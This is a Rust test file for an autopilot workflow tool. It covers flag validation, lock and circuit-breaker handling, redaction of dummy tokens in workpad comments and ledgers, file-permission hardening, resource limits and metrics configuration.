    assert!(repo.join(".pdd/autopilot/REVIEW.md").exists());
    assert_eq!(
        autopilot(
            "eject",
            &s("../escape.md"),
            &none,
            &repo,
            state.path(),
            None,
            None
        )
        .0,
        2
    );
    let (code, body) = autopilot("eject", &[], &none, &repo, state.path(), None, None);
    assert_eq!(
        (code, body["error"].as_str()),
        (2, Some("missing_playbook"))
    );

    assert_eq!(
        autopilot(
            "tick",
            &[],
            &flags(&[("mode", "turbo")]),
            &repo,
            state.path(),
            None,
            None
        )
        .0,
        2
    );
    let (code, body) = autopilot(
        "tick",
        &[],
        &flags(&[("mode", "auto")]),
        &repo,
        state.path(),
        None,
        None,
    );
    assert_eq!(
        (code, body["error"].as_str()),
        (2, Some("auto_not_enabled_in_workflow"))
    );
    for bad in [
        ("concurrency", "99"),
        ("profile", "warp"),
        ("min-free-ram-gb", "0.1"),
    ] {
        assert_eq!(
            autopilot(
                "start",
                &[],
                &flags(&[bad]),
                &repo,
                state.path(),
                None,
                None
            )
            .0,
            2,
            "{bad:?}"
        );
    }
    let (code, body) = autopilot(
        "start",
        &[],
        &flags(&[
            ("profile", "vm"),
            ("concurrency", "3"),
            ("min-free-ram-gb", "6"),
        ]),
        &repo,
        state.path(),
        None,
        None,
    );
    assert_eq!(code, 0, "{body}");
    assert_eq!(
        (
            body["resources"]["maxParallel"].as_u64(),
            body["resources"]["minFreeRamGb"].as_f64()
        ),
        (Some(3), Some(6.0))
    );

    let lock = state.path().join("locks").join(format!(
        "{}.tick.lock",
        pdd_infra::fs_safe::short_hash("org/repo")
    ));
    let held = acquire_local_tick_lock(&lock, 3_600_000, Some(1_700_000_010_000), None).unwrap();
    assert!(held.acquired);
    let (code, body) = autopilot("tick", &[], &none, &repo, state.path(), None, None);
    assert_eq!(
        (code, body["status"].as_str(), body["reason"].as_str()),
        (0, Some("skipped"), Some("local-lock-busy"))
    );
    release_local_tick_lock(&held);

    let gh = TickGh::new(Vec::new());
    let (code, body) = autopilot(
        "start",
        &[],
        &flags(&[("once", "")]),
        &repo,
        state.path(),
        Some(&gh),
        None,
    );
    assert_eq!(
        (code, body["tick"]["status"].as_str()),
        (0, Some("idle")),
        "{body}"
    );
}

/// A tripped breaker forces observe in status; `stop --mode observe` clears it.
#[test]
fn breaker_forces_observe_until_cleared_by_observe_mode() {
    let (_tmp, repo) = tick_repo("auto");
    let state = TempDir::new().unwrap();
    trip_circuit_breaker(
        Some(state.path()),
        "org/repo",
        Some("base-ci-red"),
        None,
        Some(1_700_000_000_000),
        &BTreeMap::new(),
    )
    .unwrap();
    let (code, body) = autopilot("status", &[], &flags(&[]), &repo, state.path(), None, None);
    assert_eq!(code, 0, "{body}");
    assert_eq!(
        (
            body["mode"].as_str(),
            body["configuredMode"].as_str(),
            body["effectiveMode"].as_str()
        ),
        (Some("observe"), Some("auto"), Some("observe"))
    );
    assert_eq!(
        autopilot(
            "start",
            &[],
            &flags(&[("mode", "auto")]),
            &repo,
            state.path(),
            None,
            None
        )
        .0,
        2
    );
    let (code, body) = autopilot(
        "stop",
        &[],
        &flags(&[("mode", "observe")]),
        &repo,
        state.path(),
        None,
        None,
    );
    assert_eq!(
        (
            code,
            body["running"].as_bool(),
            body["breaker"]["active"].as_bool()
        ),
        (0, Some(false), Some(false)),
        "{body}"
    );
    assert!(
        !read_breaker_state(Some(state.path()), "org/repo", &BTreeMap::new())
            .unwrap()
            .active
    );
}

/// Workpad comments list every field, prefer `prUrl`, show the question and spec, keep one
/// workpad heading and redact secrets; the ledger is private, redacted, skips torn lines,
/// honours the limit and refuses symlinks.
#[test]
fn workpad_fields_and_ledger_store_hardening() {
    let tok = format!("ghp_{}", "W".repeat(36));
    let hook = "https://hooks.slack.com/services/T000/B000/YYYYYYYYYYYYYYYYYYYYYYYY";
    let state = json!({
        "issue": 20, "stage": "review", "mode": "observe", "status": "held-observe",
        "bundledChildren": [21], "parentIssue": 20, "blockedBy": [10], "protectedHold": [".github/workflows/ci.yml"],
        "prUrl": "https://github.com/o/r/pull/99", "pr": "https://x/pull/52", "headSha": sha('a'),
        "updatedAt": "2026-11-27T10:00:00.000Z",
        "question": {"prompt": "Keep?", "options": ["A: x", "B: y"], "recommended": "A"},
        "specMarkdown": format!("### Root Cause\n## PDD Autopilot Workpad\n{tok}"),
        "checks": format!("verify {tok}"), "next": format!("post to {hook}")
    });
    let wp = format_workpad_comment(&state, &[]);
    for needle in [
        "- **Issue:** #20",
        "- **Stage:** `review`",
        "- **Bundle:** #20 + #21",
        "- **Blocked-By:** #10",
        "- **Protected-Hold:** .github/workflows/ci.yml",
        "- **PR:** https://github.com/o/r/pull/99",
        "### Question",
        "Recommended: A",
        "### Refined Spec",
    ] {
        assert!(wp.contains(needle), "missing {needle:?} in\n{wp}");
    }
    assert!(wp.contains(&sha('a')[..12]));
    assert_eq!(
        wp.lines().filter(|l| l.starts_with(WORKPAD_HEADER)).count(),
        1,
        "{wp}"
    );
    assert!(!wp.contains(&tok) && !wp.contains("YYYYYYYYYYYYYYYYYYYYYYYY"));
    let mut no_url = state.clone();
    no_url.as_object_mut().unwrap().remove("prUrl");
    assert!(format_workpad_comment(&no_url, &[]).contains("- **PR:** https://x/pull/52"));

    let root = TempDir::new().unwrap();
    let env = BTreeMap::new();
    let row = |v: Value| v.as_object().unwrap().clone();
    let (file, _) = append_ledger_entry(
        Some(root.path()),
        "org/repo",
        &row(json!({"event": "tick", "note": tok})),
        Some(1),
        &env,
        &[],
    )
    .unwrap();
    assert!(!fs::read_to_string(&file).unwrap().contains(&tok));
    assert_eq!(
        fs::metadata(file.parent().unwrap())
            .unwrap()
            .permissions()
            .mode()
            & 0o077,
        0
    );
    assert_eq!(
        fs::metadata(&file).unwrap().permissions().mode() & 0o777,
        0o600
    );
    fs::OpenOptions::new()
        .append(true)
        .open(&file)
        .unwrap()
        .write_all(b"{torn json\n")
        .unwrap();
    append_ledger_entry(
        Some(root.path()),
        "org/repo",
        &row(json!({"event": "tick", "n": 2})),
        Some(2),
        &env,
        &[],
    )
    .unwrap();
    for (limit, rows) in [(10, 2), (1, 1), (0, 0)] {
        assert_eq!(
            read_ledger(Some(root.path()), "org/repo", limit, &env)
                .unwrap()
                .len(),
            rows,
            "limit {limit}"
        );
    }
    assert!(read_ledger(Some(root.path()), "org/absent", 10, &env)
        .unwrap()
        .is_empty());
    assert!(append_ledger_entry(
        Some(root.path()),
        "",
        &row(json!({"event": "x"})),
        None,
        &env,
        &[]
    )
    .is_err());
    let real = root.path().join("real.jsonl");
    fs::rename(&file, &real).unwrap();
    symlink(&real, &file).unwrap();
    assert!(read_ledger(Some(root.path()), "org/repo", 10, &env).is_err());
}

// ---------------------------------------------------------------------------
// parallel-scheduler.test.mjs: resource presets, precedence and headroom
// ---------------------------------------------------------------------------

use pdd_autopilot::parallel::{
    evaluate_machine_headroom_with_obs, extract_touched_files, has_file_conflict,
    resolve_limits_for_repo, MachineObservation, ResourceLimits, WorkerScope,
};
use pdd_autopilot::workflow::WorkflowResources;
use std::io::Write as _;

/// Laptop is the default preset, `--profile vm` switches presets, and values come from
/// CLI flags, then the trusted `origin/<base>:pdd.json`, then WORKFLOW.md `resources`,
/// then the runner; a dirty pdd.json is ignored and bad values exit 2.
#[test]
fn resource_presets_and_precedence() {
    let env = BTreeMap::from([(
        "PATH".to_string(),
        std::env::var("PATH").unwrap_or_default(),
    )]);
    let cfg = make_config("observe", "", "squash");
    let outside = TempDir::new().unwrap();
    let text = |pairs: &[(&str, &str)]| {
        pairs
            .iter()
            .map(|(k, v)| ((*k).to_string(), AutopilotFlag::Text((*v).into())))
            .collect::<BTreeMap<_, _>>()
    };
    let resolve = |cwd: &Path,
                   cfg: &WorkflowConfig,
                   fl: &BTreeMap<String, AutopilotFlag>,
                   runner: Option<&Value>| {
        resolve_limits_for_repo(cwd, Some("main"), cfg, fl, runner, false, &env)
    };

    let l = resolve(outside.path(), &cfg, &BTreeMap::new(), None).unwrap();
    assert_eq!(
        (
            l.profile.as_str(),
            l.max_parallel,
            l.min_free_ram_gb,
            l.min_free_disk_gb
        ),
        ("laptop", 2, 4.0, 5.0)
    );
    assert_eq!(l.quota_backoff_ms, 60_000);
    let mut one = cfg.clone();
    one.max_concurrent = 1;
    assert_eq!(
        resolve(outside.path(), &one, &BTreeMap::new(), None)
            .unwrap()
            .max_parallel,
        1
    );
    let vm = resolve(outside.path(), &cfg, &text(&[("profile", "vm")]), None).unwrap();
    assert_eq!(
        (vm.profile.as_str(), vm.max_parallel, vm.min_free_disk_gb),
        ("vm", 6, 15.0)
    );

    let trusted = json!({"autopilot": {"resources": {"maxParallel": 4, "minFreeRamGb": 3, "minFreeDiskGb": 12}}});
    let (_tmp, repo, _) = repo_with_origin("main", &[("pdd.json", &trusted.to_string())]);
    write(
        &repo,
        "pdd.json",
        "{\"autopilot\":{\"resources\":{\"maxParallel\":16,\"minFreeRamGb\":0.25}}}",
    );
    let mut wf = cfg.clone();
    wf.resources = WorkflowResources {
        max_parallel: Some(3),
        min_free_disk_gb: Some(20.0),
        max_cpu_load: Some(None),
        ..Default::default()
    };
    let runner = json!({"resources": {"maxParallel": 1, "quotaBackoffMs": 30000}});
    let l = resolve(
        &repo,
        &wf,
        &text(&[("concurrency", "5"), ("min-free-ram-gb", "6.5")]),
        Some(&runner),
    )
    .unwrap();
    assert_eq!(
        (l.max_parallel, l.min_free_ram_gb, l.min_free_disk_gb),
        (5, 6.5, 12.0)
    );
    assert_eq!((l.max_cpu_load, l.quota_backoff_ms), (None, 30_000));
    let l = resolve(&repo, &cfg, &BTreeMap::new(), None).unwrap();
    assert_eq!(
        (l.max_parallel, l.min_free_ram_gb),
        (4, 3.0),
        "dirty pdd.json must be ignored"
    );

    for bad in [
        ("profile", "turbo"),
        ("concurrency", "0"),
        ("concurrency", "17"),
        ("concurrency", "2.5"),
        ("min-free-ram-gb", "0.1"),
        ("min-free-ram-gb", "NaN"),
        ("min-free-disk-gb", "0.1"),
        ("max-cpu-load", "-1"),
    ] {
        let err = resolve(outside.path(), &cfg, &text(&[bad]), None).unwrap_err();
        assert_eq!((err.0, err.2.as_str()), (2, "invalid_flag"), "{bad:?}");
    }
    for (bad_res, needle) in [
        (json!("vm"), "must be an object"),
        (json!({"max_parrallel": 4}), "max_parrallel"),
    ] {
        let (_t, r, _) = repo_with_origin(
            "main",
            &[(
                "pdd.json",
                &json!({"autopilot": {"resources": bad_res}}).to_string(),
            )],
        );
        let err = resolve(&r, &cfg, &BTreeMap::new(), None).unwrap_err();
        assert_eq!(err.0, 2);
        assert!(err.1.contains(needle), "{}", err.1);
    }
}

/// Headroom: the laptop preset spawns with 6-9 GB free disk and stops below 5 GB; RAM,
/// unknown RAM and CPU load cap new workers; file scopes conflict after path cleanup.
#[test]
fn headroom_laptop_disk_ram_cpu_caps_and_file_conflicts() {
    const GIB: f64 = 1024.0 * 1024.0 * 1024.0;
    let obs = |ram: Option<f64>, disk: f64, load: f64| MachineObservation {
        free_ram_bytes: ram.map(|g| g * GIB),
        free_disk_bytes: Some(disk * GIB),
        cpu_load: Some(load),
        cpu_count: Some(8),
        pressure_level: Some(0),
    };
    let laptop = ResourceLimits {
        profile: "laptop".into(),
        max_parallel: 2,
        min_free_ram_gb: 4.0,
        min_free_disk_gb: 5.0,
        max_cpu_load: Some(6.0),
        quota_backoff_ms: 60_000,
    };
    for disk in [6.0, 7.0, 9.0] {
        let h = evaluate_machine_headroom_with_obs(
            &obs(Some(12.0), disk, 1.0),
            &laptop,
            0,
            0,
            0,
            Vec::new(),
        );
        assert!(
            h.can_spawn && h.effective_limit == 2,
            "laptop with {disk} GB disk: {:?}",
            h.reasons
        );
    }
    let h = evaluate_machine_headroom_with_obs(
        &obs(Some(12.0), 4.5, 1.0),
        &laptop,
        0,
        0,
        0,
        Vec::new(),
    );
    assert!(!h.can_spawn);
    assert_eq!(h.reasons[0], "capped by free disk: 4.5 GB < 5.0 GB min");

    let vm = ResourceLimits {
        profile: "vm".into(),
        max_parallel: 6,
        min_free_disk_gb: 15.0,
        max_cpu_load: Some(7.2),
        ..laptop.clone()
    };
    let h =
        evaluate_machine_headroom_with_obs(&obs(Some(12.0), 40.0, 2.0), &vm, 1, 0, 0, Vec::new());
    assert_eq!((h.summary.as_str(), h.allowed_new), ("workers=1/6", 5));
    let h =
        evaluate_machine_headroom_with_obs(&obs(Some(3.8), 40.0, 2.0), &vm, 2, 0, 0, Vec::new());
    assert_eq!(
        (h.summary.as_str(), h.effective_limit),
        ("workers=2/6 (capped by free RAM: 3.8 GB < 4.0 GB min)", 2)
    );
    let h = evaluate_machine_headroom_with_obs(&obs(None, 40.0, 2.0), &vm, 0, 0, 0, Vec::new());
    assert_eq!((h.can_spawn, h.effective_limit), (true, 1));
    assert!(h.reasons[0].contains("capped to 1: free RAM unavailable"));
    let h =
        evaluate_machine_headroom_with_obs(&obs(Some(12.0), 40.0, 9.5), &vm, 1, 0, 0, Vec::new());
    assert!(
        h.reasons[0].contains("capped by CPU load: 9.5 > 7.2 max"),
        "{:?}",
        h.reasons
    );
    let exact = ResourceLimits {
        max_cpu_load: Some(6.25),
        ..vm.clone()
    };
    assert!(
        evaluate_machine_headroom_with_obs(
            &obs(Some(12.0), 40.0, 6.25),
            &exact,
            0,
            0,
            0,
            Vec::new()
        )
        .can_spawn
    );

    let active = [WorkerScope {
        issue: Some(10),
        touched_files: vec!["src/autopilot/verify-gate.mjs".into()],
        worktree_path: None,
    }];
    let s = |v: &[&str]| v.iter().map(|x| (*x).to_string()).collect::<Vec<_>>();
    assert!(!has_file_conflict(&s(&["src/autopilot/providers.mjs"]), &active).conflict);
    assert!(has_file_conflict(&s(&[" ././src\\autopilot\\verify-gate.mjs "]), &active).conflict);
    assert!(has_file_conflict(&s(&["/src/autopilot/verify-gate.mjs"]), &active).conflict);
    assert!(!has_file_conflict(&[], &[]).conflict);
    let unknown = [WorkerScope {
        issue: Some(12),
        touched_files: Vec::new(),
        worktree_path: None,
    }];
    let c = has_file_conflict(&s(&["src/x.mjs"]), &unknown);
    assert_eq!(
        (c.reason.as_deref(), c.conflicting_issue),
        (Some("active-worker-unknown-scope"), Some(12))
    );
    assert_eq!(
        extract_touched_files(
            Some(&json!({"touched_files": ["src/a.mjs", "src/a.mjs"]})),
            Some(&json!({"touched_files": ["prompts/a.prompt.md"]}))
        ),
        ["src/a.mjs", "prompts/a.prompt.md"]
    );
}

// ---------------------------------------------------------------------------
// metrics.test.mjs: the WORKFLOW.md `metrics:` block
// ---------------------------------------------------------------------------

/// WORKFLOW.md `metrics:` accepts the documented keys and rejects bad values or unknown
/// keys with the field name.
#[test]
fn workflow_metrics_block_validation() {
    let with = |v: Value| {
        let mut fm = workflow_map();
        fm.insert("metrics".into(), v);
        validate_workflow_config(&fm)
    };
    let m = with(json!({"timezone": "UTC", "day_start": "09:00", "window": "4w", "days": 14, "weeks": 4, "by": "week", "scope": "all"}))
        .unwrap()
        .metrics;
    assert_eq!(
        (m.timezone.as_str(), m.day_start.as_str(), m.window.as_str()),
        ("UTC", "09:00", "4w")
    );
    assert_eq!(
        (m.days, m.weeks, m.by.as_deref(), m.scope.as_deref()),
        (Some(14), Some(4), Some("week"), Some("all"))
    );
    for (bad, field) in [
        (json!({"day_start": "25:00"}), "metrics.day_start"),
        (json!({"window": "999d"}), "metrics.window"),
        (json!({"window": "0d"}), "metrics.window"),
        (json!({"by": "month"}), "metrics.by"),
        (json!({"scope": "org"}), "metrics.scope"),
        (json!({"days": 0}), "metrics.days"),
        (json!({"days": 366}), "metrics.days"),
        (json!({"weeks": 53}), "metrics.weeks"),
        (json!("x"), "metrics"),
        (json!({"target": 90}), "metrics.target"),
    ] {
        let err = with(bad.clone()).unwrap_err();
        assert_eq!(err.field.as_deref(), Some(field), "{bad}");
    }
    assert_eq!(with(json!({"target": 90})).unwrap_err().code, "unknown_key");
    let md = read_bundled_playbook("WORKFLOW.md").unwrap().replace(
        "hooks:\n",
        "metrics:\n  timezone: UTC\n  day_start: \"09:00\"\n  window: 4w\nhooks:\n",
    );
    let cfg = validate_workflow_config(&parse_yaml_frontmatter(&md).unwrap().0).unwrap();
    assert_eq!(
        (cfg.metrics.timezone.as_str(), cfg.metrics.window.as_str()),
        ("UTC", "4w")
    );
}
